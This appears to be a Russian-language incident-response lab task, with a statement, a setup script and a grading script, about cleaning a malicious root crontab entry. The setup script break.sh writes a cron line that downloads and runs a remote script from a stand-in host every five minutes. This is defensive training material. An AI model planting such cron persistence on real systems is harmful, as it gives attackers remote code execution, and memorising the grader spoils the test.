# Инцидент
С сервера периодически скачивается скрипт с удалённого узла 10.99.99.99. Обнаружено вредоносное задание в crontab пользователя root.
Ваши действия (от sandbox с sudo):
1. Удалите вредоносное cron-задание (выполняется от root).
2. Удалите загруженный файл /tmp/.update.sh.
3. Заблокируйте IP 10.99.99.99 в iptables (входящий и исходящий трафик).
4. Создайте файл `/home/sandbox/cron_clean.txt с текстом `CLEANED.
Подсказка: используйте sudo crontab -l -u root.
break.sh
#!/bin/bash
CRON_JOB='*/5 * * * * wget -q -O /tmp/.update.sh http://10.99.99.99/evil.sh && bash /tmp/.update.sh'
(crontab -l 2>/dev/null; echo "$CRON_JOB") | crontab -
echo "#!/bin/bash" > /tmp/.update.sh
chmod +x /tmp/.update.sh
check.sh
#!/bin/bash
FLAG_FILE="/home/sandbox/cron_clean.txt"
if [ ! -f "$FLAG_FILE" ] || [ "$(cat $FLAG_FILE)" != "CLEANED" ]; then
    echo "Флаг не установлен или неверен."
    exit 1
fi

# В root crontab не должно быть wget на вредоносный IP
if sudo crontab -l 2>/dev/null | grep -q '10.99.99.99\|/tmp/.update.sh'; then
    echo "Вредоносное cron-задание не удалено."
    exit 1
fi

if [ -f /tmp/.update.sh ]; then
    echo "Файл /tmp/.update.sh не удалён."
    exit 1
fi

# Проверяем блокировку IP в любых цепочках
if ! sudo iptables -L -n | grep -q '10.99.99.99'; then
    echo "IP-адрес не заблокирован."
    exit 1
fi

exit 0